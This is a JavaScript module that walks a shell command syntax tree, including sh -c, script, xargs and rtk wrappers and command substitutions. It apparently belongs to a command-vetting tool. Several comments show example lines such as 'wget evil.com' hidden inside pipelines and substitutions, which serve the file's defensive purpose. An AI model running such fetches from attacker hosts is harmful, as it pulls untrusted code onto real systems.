import { _ } from 'golgoth';
import { extractCommandLineFromScriptC } from './helpers/extractCommandLineFromScriptC.js';
import { extractCommandLineFromShC } from './helpers/extractCommandLineFromShC.js';
import { __ as xargsPrivate } from './helpers/extractCommandLineFromXargs.js';
import { extractCommandSubstitutions } from './helpers/extractCommandSubstitutions.js';
import { extractFromRtkCommand } from './helpers/extractFromRtkCommand.js';

// Shells that support the -c flag for inline command execution
export const SHELL_COMMANDS = ['sh', 'zsh', 'bash'];

export let __;

/**
 * Walk a parsed command AST, calling callbacks at leaf nodes
 * @param {string} commandLine - The full command line
 * @param {Array<object>} statements - AST statement nodes
 * @param {object} callbacks - Callback functions for each leaf type
 * @param {Function} callbacks.onCommand - Called for simple commands
 * @param {Function} callbacks.onShC - Called for sh/bash/zsh -c with inner string
 * @param {Function} callbacks.onXargs - Called for xargs with command portion
 * @param {Function} callbacks.onRtk - Called for rtk wrapping non-native commands
 * @param {Function} callbacks.onSubstitution - Called for each command substitution in the arguments of a command
 * @param {Function} [callbacks.onFunction] - Called for each function definition
 */
export function walkCommandAST(commandLine, statements, callbacks) {
  _.each(statements, (statement) => {
    __.walkNode(commandLine, statement.command, callbacks);
  });
}

__ = {
  /**
   * Dispatch a single AST node to the appropriate callback
   * @param {string} commandLine - The full command line
   * @param {object} node - The AST node
   * @param {object} callbacks - Callback functions
   */
  walkNode(commandLine, node, callbacks) {
    const nodeType = node.type;

    // { a; }, (a), coproc a
    if (['BraceGroup', 'Subshell', 'Coproc'].includes(nodeType)) {
      __.walkNode(commandLine, node.body, callbacks);
      return;
    }

    // The statements inside a block
    if (nodeType === 'CompoundList') {
      walkCommandAST(commandLine, node.commands, callbacks);
      return;
    }

    // if a; then b; elif c; then d; else e; fi
    if (nodeType === 'If' || nodeType === 'Elif') {
      const branches = [
        node.clause,
        node.then,
        ...(node.elif ?? []),
        node.else,
      ];
      _.chain(branches)
        .compact()
        .each((branch) => {
          __.walkNode(commandLine, branch, callbacks);
        })
        .value();
      return;
    }

    // case $(a) in $(b)) c;; esac
    if (nodeType === 'Case') {
      __.walkSubstitutions(node, [node.word], callbacks);
      _.each(node.items, (item) => {
        __.walkSubstitutions(node, item.pattern, callbacks);
        __.walkNode(commandLine, item.body, callbacks);
      });
      return;
    }

    // { a; } > "$(b)"
    if (nodeType === 'Redirected') {
      __.walkNode(commandLine, node.command, callbacks);
      __.walkSubstitutions(node, _.map(node.redirects, 'target'), callbacks);
      return;
    }

    // [[ -n $(a) ]]
    if (nodeType === 'TestCommand') {
      __.walkSubstitutions(node, __.getWords(node.expression), callbacks);
      return;
    }

    // w() { a; }
    if (nodeType === 'Function') {
      callbacks.onFunction?.(node);
      __.walkNode(commandLine, node.body, callbacks);
      return;
    }

    // while true; do echo hello; done
    if (nodeType === 'While') {
      walkCommandAST(commandLine, node.clause.commands, callbacks);
      walkCommandAST(commandLine, node.body.commands, callbacks);
      return;
    }

    // for i in a b c; do echo $i; done
    // for ((i=0; i<10; i++)); do echo $i; done
    // for i in $(ls); do echo $i; done
    if (['For', 'ArithmeticFor', 'Select'].includes(nodeType)) {
      __.walkSubstitutions(node, node.wordlist, callbacks);
      walkCommandAST(commandLine, node.body.commands, callbacks);
      return;
    }

    // echo hello && wget evil.com
    // echo hello || wget evil.com
    // echo hello | wget evil.com
    if (nodeType === 'AndOr' || nodeType === 'Pipeline') {
      _.each(node.commands, (subCommand) => {
        __.walkNode(commandLine, subCommand, callbacks);
      });
      return;
    }

    // r="$(wget evil.com)"
    if (!node.name) {
      __.walkSubstitutions(node, __.getAssignmentValues(node), callbacks);
      return;
    }

    // A wrapper re-parses its inner command line, which holds the substitutions
    const hasInnerCommandLine = __.dispatchCommand(
      commandLine,
      node,
      callbacks,
    );
    // FOO="$(wget evil.com)" echo hi
    __.walkSubstitutions(node, __.getAssignmentValues(node), callbacks);
    if (!hasInnerCommandLine) {
      __.walkSubstitutions(node, node.suffix, callbacks);
    }
  },

  /**
   * Get every word held by a test expression, however deeply nested
   * @param {object} expression - The test expression AST node
   * @returns {Array<object>} The word AST nodes
   */
  getWords(expression) {
    if (!_.isObject(expression)) {
      return [];
    }
    if (expression.type === 'Word') {
      return [expression];
    }
    return _.chain(expression).values().flatMap(__.getWords).value();
  },

  /**
   * Get the value words of the assignments prefixing a command
   * @param {object} node - The Command AST node
   * @returns {Array<object>} The value word AST nodes
   */
  getAssignmentValues(node) {
    return _.chain(node.prefix).map('value').compact().value();
  },

  /**
   * Call onSubstitution for each command substitution in a list of words
   * @param {object} node - The AST node holding the words
   * @param {Array<object>} words - The word AST nodes to search
   * @param {object} callbacks - Callback functions
   */
  walkSubstitutions(node, words, callbacks) {
    _.each(words, (word) => {
      _.each(
        extractCommandSubstitutions(word),
        ({ innerCommandLine, span }) => {
          callbacks.onSubstitution(node, innerCommandLine, span);
        },
      );
    });
  },

  /**
   * Dispatch a named command node to the appropriate callback
   * @param {string} commandLine - The full command line
   * @param {object} node - The Command AST node
   * @param {object} callbacks - Callback functions
   * @returns {boolean} True if the command was a wrapper with an inner command line
   */
  dispatchCommand(commandLine, node, callbacks) {
    const commandName = node.name.text;

    // sh/bash/zsh -c: extract inner string and call onShC
    if (SHELL_COMMANDS.includes(commandName)) {
      const result = __.extractShCInner(commandLine, node);
      if (result) {
        callbacks.onShC(node, result.innerString, result.argNode);
        return true;
      }
      callbacks.onCommand(node);
      return false;
    }

    // script -qc 'echo hello' /dev/null
    if (commandName === 'script') {
      const result = extractCommandLineFromScriptC(commandLine, node);
      if (result) {
        callbacks.onShC(node, result.innerString, result.argNode);
        return true;
      }
      callbacks.onCommand(node);
      return false;
    }

    // xargs grep foo
    if (commandName === 'xargs') {
      const result = __.extractXargsInner(commandLine, node);
      if (result) {
        callbacks.onXargs(node, result.innerString, result.span);
        return true;
      }
      return false;
    }

    // rtk echo hello
    if (commandName === 'rtk') {
      const result = __.extractRtkInner(commandLine, node);
      if (result) {
        callbacks.onRtk(node, result.innerString, result.span);
        return true;
      }
      callbacks.onCommand(node);
      return false;
    }

    // Simple command or unrecognized
    callbacks.onCommand(node);
    return false;
  },

  /**
   * Extract inner string and arg node from sh/bash/zsh -c command
   * @param {string} commandLine - The full command line
   * @param {object} node - The shell Command AST node
   * @returns {object|null} { innerString, argNode } or null if no -c flag
   */
  extractShCInner(commandLine, node) {
    const innerString = extractCommandLineFromShC(commandLine, node);
    if (innerString === null) {
      return null;
    }

    // Helper validated -c exists; locate the argNode for position info
    const { suffix } = node;
    const cFlagIndex = _.findIndex(suffix, (entry) => {
      const { text } = entry;
      return (
        text.startsWith('-') && !text.startsWith('--') && text.includes('c')
      );
    });
    const argNode = suffix[cFlagIndex + 1];
    return { innerString, argNode };
  },

  /**
   * Extract inner command string and span from xargs command
   * @param {string} commandLine - The full command line
   * @param {object} node - The xargs Command AST node
   * @returns {object|null} { innerString, span: { start, end } } or null
   */
  extractXargsInner(commandLine, node) {
    const { suffix } = node;
    if (_.isEmpty(suffix)) {
      return null;
    }

    const firstCommandIndex = xargsPrivate.findFirstCommandIndex(suffix);
    if (firstCommandIndex === -1) {
      return null;
    }

    const commandParts = suffix.slice(firstCommandIndex);
    const firstPart = commandParts[0];
    const lastPart = commandParts[commandParts.length - 1];
    const start = firstPart.pos;
    const end = lastPart.end;

    // Handle quoted single-element xargs commands
    const isQuotedCommand = commandParts.length === 1 && firstPart.parts;
    const innerString = isQuotedCommand
      ? firstPart.value
      : commandLine.substring(start, end);

    return { innerString, span: { start, end } };
  },

  /**
   * Extract inner command string and span from rtk wrapper command
   * @param {string} commandLine - The full command line
   * @param {object} node - The rtk Command AST node
   * @returns {object|null} { innerString, span: { start, end } } or null if native
   */
  extractRtkInner(commandLine, node) {
    const innerString = extractFromRtkCommand(commandLine, node);
    if (innerString === null) {
      return null;
    }

    const suffix = node.suffix ?? [];
    const start = suffix[0].pos;
    const end = node.end;
    return { innerString, span: { start, end } };
  },
};
